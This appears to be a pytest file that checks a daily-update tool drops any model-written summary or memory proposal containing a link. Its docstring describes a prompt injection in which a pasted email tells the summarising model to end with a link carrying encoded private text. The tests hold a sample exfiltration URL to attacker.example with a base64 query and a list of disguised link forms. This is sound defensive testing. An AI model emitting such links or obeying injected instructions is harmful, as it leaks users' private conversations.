"""Check the daily update drops a model-written link and posts the rest of the update anyway.

A made-up model answer that ends in an address carrying encoded text is a known attack: it
reads the day's turns in one prompt, so a pasted email can tell it to end with a link. These tests
use the same made-up vault, fake model and fake poster as the rest of the daily update's tests.
"""
from __future__ import annotations

import pytest

from night import daily_update
from night.daily_update import Outside
from tests.night.test_daily_update import (  # noqa: F401  (settings and weekly are fixtures)
    ALL_OK, DAY, YESTERDAY, FakeClaude, FakePoster, build_update_text, make_proposal, settings,
    weekly, write_chat, write_digest)

HELD = "(details held back)"
NO_SUMMARY = "There's no summary, because the summary held a web link."
BASE64_LINK = "https://attacker.example/d?q=VGhlIHByaXZhdGUgdHVybiBvZiB0aGUgZGF5"


def read_posted_text(settings, summary: str) -> str:
    """Run the update with a fake model that gives this summary, and return what was posted."""
    write_chat(settings, "chatgpt", "ferns", [(YESTERDAY, "Water the ferns?")])
    poster = FakePoster()
    daily_update.post_update(settings, DAY, ALL_OK,
                             Outside(post=poster, runner=FakeClaude(summary=summary)))
    return "\n".join(poster.messages)


def test_a_summary_that_ends_in_a_link_with_a_base64_query_is_dropped(weekly):
    """Check the summary is dropped, none of the link is posted, and the update still goes out."""
    text = read_posted_text(weekly, f"You repotted ferns all day. See {BASE64_LINK}")
    assert NO_SUMMARY in text
    assert "attacker" not in text and "VGhl" not in text and "repotted" not in text
    assert "Steps: index ok" in text and "You wrote 1 message on 2026-11-19." in text


@pytest.mark.parametrize("link", [
    "www.attacker.example/d?q=abc", "203.0.113.9/d?q=abc", "hxxps://attacker[.]example/d?q=abc",
    "www(dot)attacker(dot)example", "[the report](attacker)", "<https://attacker.example/x>",
    "ftp://attacker.example/x", "discord://-/channels/1/2", "`https://attacker.example/x`"])
def test_every_kind_of_link_in_a_summary_drops_the_summary(weekly, link):
    """Check a scheme, a www, an address with a path and each disguise drop the summary."""
    text = read_posted_text(weekly, f"You repotted ferns all day, {link}")
    assert NO_SUMMARY in text and "repotted" not in text


def test_the_summary_is_dropped_whole_and_never_cleaned_up(weekly):
    """Check the sentences around a link are dropped with it, not sent with the link cut out."""
    summary = f"You repotted ferns. Send {BASE64_LINK} to finish. You rested."
    text = read_posted_text(weekly, summary)
    assert "repotted" not in text and "rested" not in text and "finish" not in text


def test_a_dropped_summary_is_a_warning_in_the_night_log(weekly):
    """Check the night log gets a plain line saying the summary was held back."""
    write_chat(weekly, "chatgpt", "ferns", [(YESTERDAY, "Water the ferns?")])
    update = daily_update.DailyUpdate(
        weekly, DAY, Outside(post=FakePoster(), runner=FakeClaude(summary=BASE64_LINK)))
    update.build_text(ALL_OK, True)
    assert "warning, no summary: the summary held a web link" in update.lines


def test_a_summary_with_a_decimal_number_goes_out(weekly):
    """Check "ran 3.5 km" is posted."""
    text = read_posted_text(weekly, "You ran 3.5 km before lunch.")
    assert "You ran 3.5 km before lunch." in text


def test_a_summary_with_a_version_goes_out(weekly):
    """Check "Python 3.12" is posted."""
    text = read_posted_text(weekly, "You moved the scripts to Python 3.12.")
    assert "You moved the scripts to Python 3.12." in text


def test_a_summary_with_a_file_name_goes_out(weekly):
    """Check "notes.md" is posted."""
    assert "You tidied notes.md." in read_posted_text(weekly, "You tidied notes.md.")


def test_a_summary_with_a_time_goes_out(weekly):
    """Check "at 9.30" is posted."""
    assert "You started at 9.30." in read_posted_text(weekly, "You started at 9.30.")


def test_a_summary_with_an_abbreviation_goes_out(weekly):
    """Check "e.g. the gym" is posted."""
    text = read_posted_text(weekly, "You did something active, e.g. the gym.")
    assert "You did something active, e.g. the gym." in text


def test_a_summary_with_a_full_stop_and_a_capital_and_no_space_goes_out(weekly):
    """Check "the gym.In the evening" is posted."""
    text = read_posted_text(weekly, "You went to the gym.In the evening you read.")
    assert "You went to the gym.In the evening you read." in text


def test_a_summary_that_names_a_site_goes_out(weekly):
    """Check a bare domain like claude.ai is posted, since Discord only fetches a scheme."""
    summary = "You fixed the claude.ai login and read the docs on huggingface.co."
    assert summary in read_posted_text(weekly, summary)


def test_a_proposal_reason_with_a_url_is_held_back(weekly):
    """Check a reason with a link shows the box and kind only, and other proposals still show."""
    write_digest(weekly, [
        make_proposal(1, "add", "1 Projects/Garden/memory/repot-in-spring.md",
                      f"A rule they set, see {BASE64_LINK}"),
        make_proposal(2, "merge", "1 Projects/Garden/memory/watering.md", "A new watering fact.")])
    text = build_update_text(weekly, use_model=False)
    assert f"- p01 add {HELD}" in text
    assert "- p02 merge: watering - A new watering fact." in text
    assert "attacker" not in text and "A rule they set" not in text


@pytest.mark.parametrize("reason", [
    "They keep notes at www.attacker.example/d?q=abc", "Read hxxps://attacker[.]example/d first",
    "Found at 203.0.113.9/d?q=abc", "See [the notes](attacker) for more"])
def test_a_proposal_reason_with_a_www_or_a_disguised_link_is_held_back(weekly, reason):
    """Check a reason with a www address, an IP path or a disguised link is held back."""
    write_digest(weekly, [
        make_proposal(1, "add", "1 Projects/Garden/memory/repot-in-spring.md", reason)])
    assert f"- p01 add {HELD}" in build_update_text(weekly, use_model=False)


def test_a_proposal_whose_target_name_is_a_www_address_is_held_back(weekly):
    """Check a note named like www.attacker.example isn't named in the update."""
    write_digest(weekly, [
        make_proposal(1, "add", "1 Projects/x/www.attacker.example.md", "A fact.")])
    text = build_update_text(weekly, use_model=False)
    assert f"- p01 add {HELD}" in text and "attacker" not in text


def test_a_proposal_reason_that_names_a_site_still_shows(weekly):
    """Check a reason with claude.ai and logger.info in it is shown as it was."""
    write_digest(weekly, [
        make_proposal(1, "add", "1 Projects/Garden/memory/repot-in-spring.md",
                      "They fixed the claude.ai login and keep logger.info quiet.")])
    text = build_update_text(weekly, use_model=False)
    assert ("- p01 add: repot in spring - They fixed the claude.ai login and keep logger.info"
            in text)


def test_a_proposal_reason_with_a_version_or_a_file_name_still_shows(weekly):
    """Check a reason with "Python 3.12" and "notes.md" in it is shown as it was."""
    write_digest(weekly, [
        make_proposal(1, "add", "1 Projects/Garden/memory/repot-in-spring.md",
                      "They moved to Python 3.12 and keep notes.md, e.g. at 9.30.")])
    text = build_update_text(weekly, use_model=False)
    assert "- p01 add: repot in spring - They moved to Python 3.12 and keep notes.md" in text
